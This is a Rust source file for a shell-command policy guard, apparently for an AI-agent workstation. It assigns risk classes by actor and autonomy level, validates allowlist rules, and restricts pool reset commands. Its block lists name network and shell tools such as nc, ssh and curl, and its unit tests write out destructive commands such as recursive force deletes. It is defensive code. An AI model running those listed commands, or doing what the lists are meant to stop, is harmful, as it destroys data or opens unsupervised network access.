use serde_json::{Value, json};
use workstation_cmd_guard::{ShellAnalysis, ShellInvocation};
use workstation_protocol::{GateChoice, PolicyRuleRecord};

pub fn sha256_hex(data: &[u8]) -> String {
    use sha2::{Digest, Sha256};
    let mut h = Sha256::new();
    h.update(data);
    hex::encode(h.finalize())
}

pub fn canonical_json(v: &Value) -> String {
    fn canon(v: &Value) -> String {
        match v {
            Value::Object(map) => {
                let mut keys: Vec<&String> = map.keys().collect();
                keys.sort();
                let inner: Vec<String> = keys
                    .into_iter()
                    .map(|k| {
                        format!(
                            "{}:{}",
                            serde_json::to_string(k).unwrap_or_default(),
                            canon(&map[k])
                        )
                    })
                    .collect();
                format!("{{{}}}", inner.join(","))
            }
            Value::Array(arr) => {
                let items: Vec<String> = arr.iter().map(canon).collect();
                format!("[{}]", items.join(","))
            }
            other => serde_json::to_string(other).unwrap_or_default(),
        }
    }
    canon(v)
}

pub fn action_digest(action: &Value) -> String {
    format!("sha256:{}", sha256_hex(canonical_json(action).as_bytes()))
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ActorKind {
    LocalUser,
    Rollback,
    System,
    Agent,
    RemoteUser,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ActorContext {
    pub actor_id: String,
    pub kind: ActorKind,
    pub scopes: Vec<String>,
}

impl ActorContext {
    pub fn from_actor_id(actor: &str) -> Self {
        let a = actor.trim();
        let kind = match a {
            "local-user" | "desktop-nsh-studio" | "desktop" | "studio-test" => ActorKind::LocalUser,
            "rollback" => ActorKind::Rollback,
            "system" | "workflow_engine" => ActorKind::System,
            s if s.starts_with("agent") || s.starts_with("acp") || s.starts_with("omp") => {
                ActorKind::Agent
            }
            s if s.starts_with("remote") => ActorKind::RemoteUser,
            _ => ActorKind::LocalUser,
        };
        Self {
            actor_id: a.to_string(),
            kind,
            scopes: Vec::new(),
        }
    }

    pub fn from_transport(
        principal: impl Into<String>,
        is_local_full: bool,
        scopes: Vec<String>,
    ) -> Self {
        Self {
            actor_id: principal.into(),
            kind: if is_local_full {
                ActorKind::LocalUser
            } else {
                ActorKind::RemoteUser
            },
            scopes,
        }
    }

    pub fn with_requested_actor(&self, requested: Option<&str>) -> Self {
        if self.kind == ActorKind::RemoteUser {
            return self.clone();
        }
        match requested.map(str::trim).filter(|s| !s.is_empty()) {
            Some(req) => {
                let mut ctx = Self::from_actor_id(req);
                ctx.scopes = self.scopes.clone();
                ctx
            }
            None => self.clone(),
        }
    }

    pub fn is_remote(&self) -> bool {
        self.kind == ActorKind::RemoteUser
    }

    pub fn is_local_full(&self) -> bool {
        !self.is_remote()
    }

    pub fn has_scope(&self, required: &str) -> bool {
        if self.is_local_full() {
            return true;
        }
        self.has_explicit_scope(required)
    }

    pub fn has_explicit_scope(&self, required: &str) -> bool {
        self.scopes
            .iter()
            .any(|s| s == required || s == "local:all")
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct GraphMutationPolicy {
    pub allow_force_locked: bool,
    pub allow_force_unlocked_override: bool,
}

impl GraphMutationPolicy {
    pub fn for_actor(actor: &ActorContext) -> Self {
        match actor.kind {
            ActorKind::LocalUser | ActorKind::Rollback | ActorKind::System => Self {
                allow_force_locked: true,
                allow_force_unlocked_override: true,
            },
            ActorKind::Agent | ActorKind::RemoteUser => Self {
                allow_force_locked: false,
                allow_force_unlocked_override: false,
            },
        }
    }
}

#[derive(Debug, Clone, PartialEq)]
pub struct PolicyDecision {
    pub allowed_without_gate: bool,
    pub risk_class: String,
    pub reason: String,
    pub action_digest: String,
}

pub fn autonomy_rank(profile: &str) -> u8 {
    match profile {
        "A1" => 1,
        "A2" => 2,
        "A3" => 3,
        "A4" => 4,
        _ => 2,
    }
}

pub fn evaluate_shell_with_analysis(
    command: &str,
    cwd: &str,
    autonomy_profile: &str,
) -> (PolicyDecision, ShellAnalysis) {
    let analysis = workstation_cmd_guard::analyze(command);
    let action = json!({ "kind": "shell", "command": command, "cwd": cwd });
    let decision = classify_analysis(command, cwd, autonomy_profile, &analysis, action);
    (decision, analysis)
}

pub fn evaluate_shell(command: &str, cwd: &str, autonomy_profile: &str) -> PolicyDecision {
    evaluate_shell_with_analysis(command, cwd, autonomy_profile).0
}

pub fn risk_rank(risk: &str) -> u8 {
    match risk {
        "low" => 1,
        "medium" => 2,
        "high" => 3,
        "critical" => 4,
        _ => 3,
    }
}

fn has_unsafe_allowlist_signal(signals: &[String]) -> bool {
    signals.iter().any(|s| {
        matches!(
            s.as_str(),
            "pipe_to_shell"
                | "eval_usage"
                | "process_substitution"
                | "command_substitution"
                | "dynamic_program_name"
                | "complexity_limit_exceeded"
                | "shell_dash_c"
                | "nested_shell_script"
                | "inline_script_execution"
        ) || s.contains("rm_rf")
            || s.contains("recursive_force")
            || s.contains("sudo")
            || s.contains("doas")
            || s.contains("mkfs")
            || s.contains("diskutil")
            || s.contains("force_push")
            || s.contains("git_push_force")
            || s.contains("reset_hard")
    })
}

fn is_wildcard_restricted_interpreter(program: &str) -> bool {
    let norm = workstation_cmd_guard::normalize_program_name(program).to_ascii_lowercase();
    matches!(
        norm.as_str(),
        "python"
            | "python3"
            | "node"
            | "perl"
            | "ruby"
            | "awk"
            | "sh"
            | "bash"
            | "zsh"
            | "dash"
            | "ash"
            | "ksh"
            | "eval"
    )
}

fn shell_quote_token(token: &str) -> String {
    format!("'{}'", token.replace('\'', "'\\''"))
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PolicyRuleValidationError {
    pub reason_code: &'static str,
    pub message: String,
}

impl PolicyRuleValidationError {
    pub fn new(reason_code: &'static str, message: impl Into<String>) -> Self {
        Self {
            reason_code,
            message: message.into(),
        }
    }
}

impl std::fmt::Display for PolicyRuleValidationError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(&self.message)
    }
}

/// Validate and normalize `(program, prefix_tokens)` for persistent policy allowlist rules.
/// Rejects empty/whitespace programs, empty-prefix wildcard rules for script interpreters or
/// shell wrappers, and any prefix that triggers unsafe allowlist signals in `cmd-guard`.
pub fn validate_policy_rule_spec_detailed(
    program: &str,
    prefix_tokens: &[String],
) -> Result<(String, Vec<String>), PolicyRuleValidationError> {
    let prog_trimmed = program.trim();
    if prog_trimmed.is_empty() {
        return Err(PolicyRuleValidationError::new(
            "policy_prefix_empty",
            "program must not be empty",
        ));
    }
    if prog_trimmed.chars().any(char::is_whitespace) {
        return Err(PolicyRuleValidationError::new(
            "policy_program_whitespace",
            "program must be a single executable name without whitespace",
        ));
    }
    let prog_norm = workstation_cmd_guard::normalize_program_name(prog_trimmed).to_string();
    if prog_norm.is_empty() {
        return Err(PolicyRuleValidationError::new(
            "policy_prefix_empty",
            "program must not be empty",
        ));
    }
    let tokens_clean: Vec<String> = prefix_tokens
        .iter()
        .map(|t| t.trim().to_string())
        .filter(|t| !t.is_empty())
        .collect();
    if is_wildcard_restricted_interpreter(&prog_norm) && tokens_clean.is_empty() {
        return Err(PolicyRuleValidationError::new(
            "policy_prefix_bare_program",
            format!(
                "interpreter or shell wrapper '{}' requires non-empty prefixTokens",
                prog_norm
            ),
        ));
    }

    let mut synthetic = prog_norm.clone();
    for tok in &tokens_clean {
        synthetic.push(' ');
        synthetic.push_str(&shell_quote_token(tok));
    }
    let analysis = workstation_cmd_guard::analyze(&synthetic);
    if !analysis.parse_ok || analysis.invocations.len() != 1 {
        return Err(PolicyRuleValidationError::new(
            "policy_prefix_compound",
            "policy rule must represent a single valid command prefix (no pipes or chains)",
        ));
    }
    if has_unsafe_allowlist_signal(&analysis.risk_signals) {
        return Err(PolicyRuleValidationError::new(
            "policy_prefix_unsafe_signal",
            "policy rule contains unsafe shell signals and cannot be allowlisted",
        ));
    }
    Ok((prog_norm, tokens_clean))
}

pub fn validate_policy_rule_spec(
    program: &str,
    prefix_tokens: &[String],
) -> Result<(String, Vec<String>), String> {
    validate_policy_rule_spec_detailed(program, prefix_tokens).map_err(|e| e.message)
}

pub fn invocation_matches_rule(
    inv: &ShellInvocation,
    rule: &PolicyRuleRecord,
    cmd_risk: &str,
) -> bool {
    if matches!(cmd_risk, "high" | "critical") {
        return false;
    }
    if matches!(rule.max_risk_class.as_str(), "high" | "critical") {
        return false;
    }
    if risk_rank(cmd_risk) > risk_rank(&rule.max_risk_class) {
        return false;
    }
    let inv_prog = workstation_cmd_guard::normalize_program_name(&inv.program);
    let rule_prog = workstation_cmd_guard::normalize_program_name(&rule.program);
    if inv_prog.is_empty() || inv_prog != rule_prog {
        return false;
    }
    if rule.prefix_tokens.is_empty() && is_wildcard_restricted_interpreter(rule_prog) {
        return false;
    }
    let args: &[String] = if inv.argv.len() > 1 {
        &inv.argv[1..]
    } else {
        &[]
    };
    if rule.prefix_tokens.is_empty() {
        return cmd_risk == "low" && args.is_empty();
    }
    if args.len() < rule.prefix_tokens.len() {
        return false;
    }
    rule.prefix_tokens
        .iter()
        .zip(args.iter())
        .all(|(expected, actual)| expected == actual)
}

pub fn matches_persistent_allowlist(
    analysis: &ShellAnalysis,
    decision: &PolicyDecision,
    rules: &[PolicyRuleRecord],
) -> bool {
    if rules.is_empty()
        || !analysis.parse_ok
        || analysis.invocations.is_empty()
        || matches!(decision.risk_class.as_str(), "high" | "critical")
        || has_unsafe_allowlist_signal(&analysis.risk_signals)
    {
        return false;
    }
    analysis.invocations.iter().all(|inv| {
        rules
            .iter()
            .any(|rule| invocation_matches_rule(inv, rule, &decision.risk_class))
    })
}

pub fn evaluate_shell_with_rules(
    command: &str,
    cwd: &str,
    autonomy_profile: &str,
    rules: &[PolicyRuleRecord],
) -> (PolicyDecision, ShellAnalysis, bool) {
    let (mut decision, analysis) = evaluate_shell_with_analysis(command, cwd, autonomy_profile);
    if !decision.allowed_without_gate && matches_persistent_allowlist(&analysis, &decision, rules) {
        decision.allowed_without_gate = true;
        decision.reason = "已匹配持久化工作区/全局允许规则".into();
        return (decision, analysis, true);
    }
    (decision, analysis, false)
}

/// Extract `(program, prefix_tokens)` rule specs from a command when the user approves it
/// with `allow_workspace`. Requires clean parsing and refuses unsafe shell constructs.
pub fn extract_rule_specs_from_command(command: &str) -> Vec<(String, Vec<String>)> {
    let trimmed = command.trim();
    if trimmed.is_empty() {
        return Vec::new();
    }
    let analysis = workstation_cmd_guard::analyze(trimmed);
    if !analysis.parse_ok
        || analysis.invocations.is_empty()
        || has_unsafe_allowlist_signal(&analysis.risk_signals)
    {
        return Vec::new();
    }
    let mut specs = Vec::new();
    for inv in &analysis.invocations {
        let prog = workstation_cmd_guard::normalize_program_name(&inv.program).to_string();
        if prog.is_empty() {
            return Vec::new();
        }
        let prefix_tokens = if let Some(sub) = &inv.subcommand
            && !sub.trim().is_empty()
        {
            vec![sub.trim().to_string()]
        } else if inv.argv.len() >= 2
            && !inv.argv[1].trim().is_empty()
            && !inv.argv[1].starts_with('-')
        {
            vec![inv.argv[1].trim().to_string()]
        } else {
            return Vec::new();
        };
        if let Ok(entry) = validate_policy_rule_spec(&prog, &prefix_tokens)
            && !specs.contains(&entry)
        {
            specs.push(entry);
        }
    }
    specs
}

/// Parse a user-entered command prefix string (e.g. `cargo test` or `pnpm lint`) into
/// `(program, prefix_tokens)` for `policy.addRule`. Rejects compound/unparseable commands,
/// bare program names without a subcommand, and flag-only prefixes.
pub fn parse_command_prefix_rule_detailed(
    command_prefix: &str,
) -> Result<(String, Vec<String>), PolicyRuleValidationError> {
    let trimmed = command_prefix.trim();
    if trimmed.is_empty() {
        return Err(PolicyRuleValidationError::new(
            "policy_prefix_empty",
            "commandPrefix must not be empty",
        ));
    }
    let analysis = workstation_cmd_guard::analyze(trimmed);
    if !analysis.parse_ok || analysis.invocations.len() != 1 {
        return Err(PolicyRuleValidationError::new(
            "policy_prefix_compound",
            "commandPrefix must be a single valid command prefix (no pipes or chains)",
        ));
    }
    if has_unsafe_allowlist_signal(&analysis.risk_signals) {
        return Err(PolicyRuleValidationError::new(
            "policy_prefix_unsafe_signal",
            "commandPrefix contains unsafe shell signals and cannot be allowlisted",
        ));
    }
    let inv = &analysis.invocations[0];
    let prog = workstation_cmd_guard::normalize_program_name(&inv.program).to_string();
    if prog.is_empty() {
        return Err(PolicyRuleValidationError::new(
            "policy_prefix_empty",
            "commandPrefix program must not be empty",
        ));
    }
    let tokens: Vec<String> = if inv.argv.len() > 1 {
        inv.argv[1..]
            .iter()
            .map(|t| t.trim().to_string())
            .filter(|t| !t.is_empty())
            .collect()
    } else {
        Vec::new()
    };
    if tokens.is_empty() {
        return Err(PolicyRuleValidationError::new(
            "policy_prefix_bare_program",
            format!(
                "commandPrefix '{}' must include a subcommand or argument prefix (for example 'cargo test')",
                prog
            ),
        ));
    }
    if !tokens.iter().any(|t| !t.starts_with('-')) {
        return Err(PolicyRuleValidationError::new(
            "policy_prefix_flag_only",
            "commandPrefix cannot contain only flags; include a subcommand (for example 'cargo test')",
        ));
    }
    validate_policy_rule_spec_detailed(&prog, &tokens)
}

pub fn parse_command_prefix_rule(command_prefix: &str) -> Result<(String, Vec<String>), String> {
    parse_command_prefix_rule_detailed(command_prefix).map_err(|e| e.message)
}

pub fn format_rule_prefix(program: &str, prefix_tokens: &[String]) -> String {
    if prefix_tokens.is_empty() {
        program.to_string()
    } else {
        format!("{program} {}", prefix_tokens.join(" "))
    }
}

fn is_safe_readonly_git_signal(sig: &str) -> bool {
    matches!(
        sig,
        "git:status"
            | "git:diff"
            | "git:log"
            | "git:show"
            | "git:rev-parse"
            | "git:ls-files"
            | "git:grep"
            | "git:blame"
            | "git:describe"
            | "git:shortlog"
            | "git:rev-list"
            | "git:cat-file"
            | "git:merge-base"
            | "git:symbolic-ref"
            | "git:for-each-ref"
            | "git:ls-tree"
            | "git:name-rev"
            | "git:version"
            | "git:help"
    )
}

fn is_readonly_plan_invocation(inv: &ShellInvocation) -> bool {
    let prog = workstation_cmd_guard::normalize_program_name(&inv.program).to_ascii_lowercase();
    let args: &[String] = if inv.argv.len() > 1 {
        &inv.argv[1..]
    } else {
        &[]
    };
    match prog.as_str() {
        "git" => {
            let sub = inv.subcommand.as_deref().map(str::trim).unwrap_or("");
            if sub == "branch" {
                return args.iter().skip_while(|a| *a != "branch").skip(1).all(|a| {
                    matches!(
                        a.as_str(),
                        "-a" | "--all"
                            | "-r"
                            | "--remotes"
                            | "-v"
                            | "-vv"
                            | "--verbose"
                            | "--list"
                            | "--show-current"
                            | "--merged"
                            | "--no-merged"
                    )
                });
            }
            let sig = format!("git:{}", sub);
            if !is_safe_readonly_git_signal(&sig) {
                return false;
            }
            !args.iter().any(|a| {
                a == "-o" || a == "--output" || a.starts_with("--output=") || a == "--ext-diff"
            })
        }
        "find" => !args.iter().any(|a| {
            matches!(
                a.as_str(),
                "-delete"
                    | "-exec"
                    | "-execdir"
                    | "-ok"
                    | "-okdir"
                    | "-fprint"
                    | "-fprint0"
                    | "-fprintf"
                    | "-fls"
            )
        }),
        "sed" => !args.iter().any(|a| {
            a == "-i" || a == "--in-place" || a.starts_with("-i") || a.starts_with("--in-place=")
        }),
        "sort" => !args
            .iter()
            .any(|a| a == "-o" || a == "--output" || a.starts_with("--output=")),
        "fd" | "fdfind" => !args.iter().any(|a| {
            matches!(a.as_str(), "-x" | "--exec" | "-X" | "--exec-batch")
                || a.starts_with("--exec=")
                || a.starts_with("--exec-batch=")
        }),
        "yq" => !args
            .iter()
            .any(|a| a == "-i" || a == "--inplace" || a.starts_with("--inplace=")),
        "ls" | "cat" | "head" | "tail" | "rg" | "ripgrep" | "grep" | "egrep" | "fgrep" | "wc"
        | "pwd" | "tree" | "file" | "stat" | "which" | "type" | "dirname" | "basename"
        | "realpath" | "readlink" | "du" | "df" | "uname" | "id" | "whoami" | "env"
        | "printenv" | "echo" | "printf" | "true" | "false" | "test" | "[" | "nl" | "cut"
        | "uniq" | "tr" | "diff" | "cmp" | "comm" | "xxd" | "hexdump" | "od" | "strings" | "jq"
        | "ag" | "ack" | "bat" => true,
        _ => false,
    }
}

/// Returns `true` iff `command` is a statically verifiable read-only inspection command
/// safe to run during supervisor-enforced read-only plan mode.
pub fn is_readonly_plan_shell_command(command: &str) -> bool {
    let trimmed = command.trim();
    if trimmed.is_empty() {
        return false;
    }
    let analysis = workstation_cmd_guard::analyze(trimmed);
    if !analysis.parse_ok || analysis.invocations.is_empty() {
        return false;
    }
    if !analysis.redirect_targets.is_empty() || !analysis.network_urls.is_empty() {
        return false;
    }
    if analysis
        .risk_signals
        .iter()
        .any(|s| !is_safe_readonly_git_signal(s) && s != "git:branch")
    {
        return false;
    }
    analysis.invocations.iter().all(is_readonly_plan_invocation)
}

pub fn classify_analysis(
    _command: &str,
    _cwd: &str,
    autonomy_profile: &str,
    analysis: &ShellAnalysis,
    action: Value,
) -> PolicyDecision {
    let mut risk = "low";
    let mut required_rank: u8 = 2;
    let mut reason = "常规本地命令".to_string();

    if !analysis.parse_ok {
        let hard_parse_err = analysis
            .reason
            .as_deref()
            .map(|r| {
                r.contains("syntax error")
                    || r.contains("failed to parse")
                    || r.contains("empty command")
                    || r.contains("complexity limit")
            })
            .unwrap_or(false);
        if hard_parse_err {
            risk = "high";
            required_rank = 4;
            reason = format!(
                "命令语法无法安全解析，默认拒绝执行: {}",
                analysis.reason.as_deref().unwrap_or("parse failed")
            );
        } else {
            risk = "medium";
            required_rank = 3;
            reason = "命令语法解析不完整，需人工确认".into();
        }
    }

    for sig in &analysis.risk_signals {
        let s = sig.as_str();
        if s.contains("rm_rf")
            || s.contains("recursive_force")
            || s.contains("sudo")
            || s.contains("doas")
            || s.contains("mkfs")
            || s.contains("diskutil")
        {
            risk = "critical";
            required_rank = 5;
            reason = format!("高危破坏性命令信号: {}", sig);
        } else if s.contains("force_push")
            || s.contains("git_push_force")
            || s.contains("reset_hard")
        {
            if risk != "critical" {
                risk = "high";
                reason = format!("高风险 git 操作信号: {}", sig);
            }
            required_rank = required_rank.max(4);
        } else if is_safe_readonly_git_signal(s) {
            continue;
        } else if matches!(
            s,
            "pipe_to_shell"
                | "eval_usage"
                | "process_substitution"
                | "dynamic_program_name"
                | "complexity_limit_exceeded"
        ) {
            if risk != "critical" {
                risk = "high";
                reason = format!("高风险 Shell 执行信号: {}", sig);
            }
            required_rank = required_rank.max(4);
        } else if risk != "critical" && risk != "high" {
            if required_rank < 3 {
                required_rank = 3;
                risk = "medium";
            }
            if reason == "常规本地命令" {
                reason = format!("命令风险信号: {}", sig);
            }
        }
    }

    for (idx, prog) in analysis.invocations.iter().enumerate() {
        let program = workstation_cmd_guard::normalize_program_name(&prog.program);
        let sub = prog.subcommand.as_deref().unwrap_or("");
        if program == "git" {
            if sub == "push" {
                let args = &prog.argv;
                let force = args
                    .iter()
                    .any(|a| a == "--force" || a == "-f" || a.starts_with("--force-with-lease"));
                if risk != "critical" {
                    risk = "high";
                    reason = if force {
                        "git force push 需要人工裁决".into()
                    } else {
                        "推送到远端仓库属于外部可见动作，需要人工裁决".into()
                    };
                }
                required_rank = required_rank.max(4);
            } else if sub == "reset" && workstation_cmd_guard::is_git_reset_hard(&prog.argv) {
                if risk != "critical" {
                    risk = "high";
                    reason = "git reset --hard 需要人工裁决".into();
                }
                required_rank = required_rank.max(4);
            } else if sub == "merge" || sub == "rebase" {
                if required_rank < 3 {
                    risk = "medium";
                }
                required_rank = required_rank.max(3);
            }
        } else if matches!(
            program,
            "curl"
                | "wget"
                | "gh"
                | "glab"
                | "npm"
                | "pnpm"
                | "yarn"
                | "brew"
                | "cargo"
                | "pip"
                | "pip3"
        ) {
            if program == "gh" || program == "glab" {
                if prog
                    .argv
                    .iter()
                    .any(|a| a == "merge" || a == "pr" && prog.argv.iter().any(|b| b == "merge"))
                {
                    risk = "critical";
                    required_rank = 5;
                    reason = "远端合并 MR 必须由人工执行，绝不自动合并".into();
                } else if required_rank < 3 {
                    required_rank = required_rank.max(3);
                    risk = "medium";
                }
            } else if !analysis.network_urls.is_empty() && required_rank < 3 {
                required_rank = required_rank.max(3);
                risk = "medium";
            }
            let _ = idx;
        } else if matches!(program, "sudo" | "doas" | "mkfs" | "diskutil") {
            risk = "critical";
            required_rank = 5;
            reason = format!("高危特权或破坏性命令: {} 需要人工裁决", program);
        } else if program == "rm" && workstation_cmd_guard::is_rm_recursive_force(&prog.argv) {
            risk = "critical";
            required_rank = 5;
            reason = "高危破坏性命令: rm -rf 需要人工裁决".into();
        } else if matches!(program, "rm" | "unlink" | "shred" | "chmod" | "chown")
            && required_rank < 3
        {
            risk = "medium";
            required_rank = required_rank.max(3);
        }
    }

    if !analysis.redirect_targets.is_empty() && risk == "low" {
        risk = "medium";
        required_rank = required_rank.max(2);
    }
    if !analysis.network_urls.is_empty() && required_rank < 3 {
        required_rank = 3;
        risk = "medium";
    }

    let profile_rank = autonomy_rank(autonomy_profile);
    let allowed = required_rank <= profile_rank && risk != "critical";
    PolicyDecision {
        allowed_without_gate: allowed,
        risk_class: risk.to_string(),
        reason,
        action_digest: action_digest(&action),
    }
}

pub fn gate_choices_for(risk_class: &str) -> Vec<GateChoice> {
    match risk_class {
        "critical" | "high" => vec![
            GateChoice {
                id: "allow_once".into(),
                label: "仅批准本次".into(),
                rule_prefixes: Vec::new(),
            },
            GateChoice {
                id: "reject_once".into(),
                label: "拒绝".into(),
                rule_prefixes: Vec::new(),
            },
        ],
        _ => vec![
            GateChoice {
                id: "allow_once".into(),
                label: "批准一次".into(),
                rule_prefixes: Vec::new(),
            },
            GateChoice {
                id: "allow_session".into(),
                label: "本任务内允许同类操作".into(),
                rule_prefixes: Vec::new(),
            },
            GateChoice {
                id: "allow_workspace".into(),
                label: "当前工作区始终允许".into(),
                rule_prefixes: Vec::new(),
            },
            GateChoice {
                id: "reject_once".into(),
                label: "拒绝".into(),
                rule_prefixes: Vec::new(),
            },
        ],
    }
}

fn is_safe_pool_reset_rm(argv: &[String]) -> bool {
    if argv.len() < 2 || workstation_cmd_guard::is_rm_recursive_force(argv) {
        return false;
    }
    let mut after_double_dash = false;
    let mut saw_target = false;
    for arg in &argv[1..] {
        if !after_double_dash && arg == "--" {
            after_double_dash = true;
            continue;
        }
        if !after_double_dash && arg.starts_with('-') {
            if arg == "--recursive" {
                return false;
            }
            if !arg.starts_with("--") && arg[1..].chars().any(|c| c == 'r' || c == 'R') {
                return false;
            }
            continue;
        }
        let path = std::path::Path::new(arg);
        if arg.trim().is_empty()
            || path.is_absolute()
            || path
                .components()
                .any(|c| matches!(c, std::path::Component::ParentDir))
        {
            return false;
        }
        saw_target = true;
    }
    saw_target
}

/// Validates a pool slot `resetCmd` before storing or executing it.
/// Returns the shell policy profile (`"A2"` or `"A3"`) to pass to
/// `verify::run_shell_capture_with_policy`, or an error reason if rejected.
pub fn validate_pool_reset_command(cmd: &str, cwd: &str) -> Result<&'static str, String> {
    let trimmed = cmd.trim();
    if trimmed.is_empty() {
        return Err("resetCmd must not be empty".into());
    }
    let (decision, analysis) = evaluate_shell_with_analysis(trimmed, cwd, "A2");
    if !analysis.parse_ok {
        return Err(format!(
            "resetCmd failed shell parsing: {}",
            analysis.reason.as_deref().unwrap_or("parse failed")
        ));
    }
    if analysis.invocations.is_empty() {
        return Err("resetCmd contains no executable command".into());
    }
    if !analysis.redirect_targets.is_empty() {
        return Err("resetCmd must not use shell file redirections".into());
    }
    if !analysis.network_urls.is_empty() {
        return Err("resetCmd must not reference network URLs".into());
    }
    if has_unsafe_allowlist_signal(&analysis.risk_signals)
        || analysis.risk_signals.iter().any(|s| {
            matches!(
                s.as_str(),
                "inline_script_execution" | "write_redirect" | "git_rebase"
            )
        })
    {
        return Err(format!(
            "resetCmd contains blocked shell risk signals: {}",
            analysis.risk_signals.join(", ")
        ));
    }
    for inv in &analysis.invocations {
        let prog = workstation_cmd_guard::normalize_program_name(&inv.program);
        if matches!(
            prog,
            "sh" | "bash"
                | "zsh"
                | "dash"
                | "ash"
                | "ksh"
                | "python"
                | "python3"
                | "node"
                | "perl"
                | "ruby"
                | "awk"
                | "php"
                | "lua"
                | "osascript"
                | "curl"
                | "wget"
                | "nc"
                | "ncat"
                | "ssh"
                | "scp"
                | "rsync"
                | "eval"
        ) {
            return Err(format!(
                "resetCmd program '{}' is not allowed in pool reset commands",
                prog
            ));
        }
    }
    if decision.allowed_without_gate {
        return Ok("A2");
    }
    if matches!(decision.risk_class.as_str(), "high" | "critical") {
        return Err(format!(
            "resetCmd blocked by shell policy (risk={}): {}",
            decision.risk_class, decision.reason
        ));
    }
    let only_safe_cleanup_signals = analysis.risk_signals.iter().all(|s| {
        matches!(
            s.as_str(),
            "dangerous_program:rm" | "git_clean" | "git:clean" | "git:checkout" | "git:restore"
        ) || is_safe_readonly_git_signal(s)
    });
    if !only_safe_cleanup_signals {
        return Err(format!(
            "resetCmd blocked by shell policy (risk={}): {}",
            decision.risk_class, decision.reason
        ));
    }
    for inv in &analysis.invocations {
        let prog = workstation_cmd_guard::normalize_program_name(&inv.program);
        let sub = inv.subcommand.as_deref().unwrap_or("");
        if prog == "rm" {
            if !is_safe_pool_reset_rm(&inv.argv) {
                return Err(
                    "resetCmd rm must be non-recursive and target relative paths inside the slot"
                        .into(),
                );
            }
        } else if matches!(prog, "unlink" | "shred" | "chmod" | "chown" | "gh" | "glab") {
            return Err(format!(
                "resetCmd program '{}' is not allowed in pool reset commands",
                prog
            ));
        } else if prog == "git" && matches!(sub, "push" | "reset" | "merge" | "rebase") {
            return Err(format!(
                "resetCmd git subcommand '{}' is not allowed in pool reset commands",
                sub
            ));
        }
    }
    Ok("A3")
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn agent_actor_cannot_force_locked_nodes() {
        let agent = ActorContext::from_actor_id("agent-omp-1");
        let pol = GraphMutationPolicy::for_actor(&agent);
        assert!(!pol.allow_force_locked);
        let local = ActorContext::from_actor_id("desktop-nsh-studio");
        assert!(GraphMutationPolicy::for_actor(&local).allow_force_locked);
    }

    #[test]
    fn from_actor_id_classifies_all_branches_and_trims_whitespace() {
        let cases = [
            ("local-user", "local-user", ActorKind::LocalUser),
            (
                "desktop-nsh-studio",
                "desktop-nsh-studio",
                ActorKind::LocalUser,
            ),
            ("desktop", "desktop", ActorKind::LocalUser),
            ("studio-test", "studio-test", ActorKind::LocalUser),
            ("  rollback \n", "rollback", ActorKind::Rollback),
            ("\tsystem  ", "system", ActorKind::System),
            ("workflow_engine", "workflow_engine", ActorKind::System),
            ("agent", "agent", ActorKind::Agent),
            ("  agent-1  ", "agent-1", ActorKind::Agent),
            ("acp-v1", "acp-v1", ActorKind::Agent),
            ("omp-rpc", "omp-rpc", ActorKind::Agent),
            ("remote", "remote", ActorKind::RemoteUser),
            (
                "  remote-mobile-2 ",
                "remote-mobile-2",
                ActorKind::RemoteUser,
            ),
            ("  unknown-caller  ", "unknown-caller", ActorKind::LocalUser),
            ("   ", "", ActorKind::LocalUser),
        ];

        for (raw, expected_id, expected_kind) in cases {
            let ctx = ActorContext::from_actor_id(raw);
            assert_eq!(ctx.actor_id, expected_id, "actor_id mismatch for {raw:?}");
            assert_eq!(ctx.kind, expected_kind, "kind mismatch for {raw:?}");
            assert!(ctx.scopes.is_empty());
        }
    }

    #[test]
    fn graph_mutation_policy_permissions_match_actor_kind() {
        let privileged = [ActorKind::LocalUser, ActorKind::Rollback, ActorKind::System];
        for kind in privileged {
            let ctx = ActorContext {
                actor_id: "id".into(),
                kind,
                scopes: vec![],
            };
            let policy = GraphMutationPolicy::for_actor(&ctx);
            assert!(
                policy.allow_force_locked,
                "{kind:?} should allow force_locked"
            );
            assert!(
                policy.allow_force_unlocked_override,
                "{kind:?} should allow force_unlocked_override"
            );
        }

        let restricted = [ActorKind::Agent, ActorKind::RemoteUser];
        for kind in restricted {
            let ctx = ActorContext {
                actor_id: "id".into(),
                kind,
                scopes: vec![],
            };
            let policy = GraphMutationPolicy::for_actor(&ctx);
            assert!(
                !policy.allow_force_locked,
                "{kind:?} must not allow force_locked"
            );
            assert!(
                !policy.allow_force_unlocked_override,
                "{kind:?} must not allow force_unlocked_override"
            );
        }
    }

    use workstation_cmd_guard::{ALGORITHM_VERSION, ShellAnalysis, ShellInvocation};

    #[test]
    fn rm_recursive_force_is_critical_and_blocked_across_a2_a3_a4() {
        for cmd in [
            "rm -rf /tmp/wb_test",
            "rm -r -f /tmp/wb_test",
            "rm -Rf /tmp/wb_test",
            "rm --recursive --force /tmp/wb_test",
            "rm -rvf /tmp/wb_test",
            "sh -c 'rm -rf /tmp/wb_test'",
        ] {
            for prof in ["A2", "A3", "A4"] {
                let d = evaluate_shell(cmd, "/tmp", prof);
                assert_eq!(
                    d.risk_class, "critical",
                    "{cmd} under {prof} must be critical"
                );
                assert!(
                    !d.allowed_without_gate,
                    "{cmd} under {prof} must require gate"
                );
            }
        }
    }

    #[test]
    fn non_recursive_rm_and_double_dash_stay_medium() {
        for cmd in [
            "rm -f /tmp/wb_test",
            "rm /tmp/wb_test",
            "rm -- -rf",
            "rm -r -- -f",
        ] {
            let d_a2 = evaluate_shell(cmd, "/tmp", "A2");
            assert_eq!(d_a2.risk_class, "medium", "{cmd} under A2 must be medium");
            assert!(
                !d_a2.allowed_without_gate,
                "{cmd} under A2 must require gate"
            );

            for prof in ["A3", "A4"] {
                let d = evaluate_shell(cmd, "/tmp", prof);
                assert_eq!(d.risk_class, "medium", "{cmd} under {prof} must be medium");
                assert!(
                    d.allowed_without_gate,
                    "{cmd} under {prof} should be allowed without gate"
                );
            }
        }
    }

    #[test]
    fn git_reset_hard_is_high_and_blocked_under_a2_a3() {
        let cmd = "git reset --hard HEAD";
        for prof in ["A2", "A3"] {
            let d = evaluate_shell(cmd, "/tmp", prof);
            assert_eq!(d.risk_class, "high", "{cmd} under {prof} must be high");
            assert!(
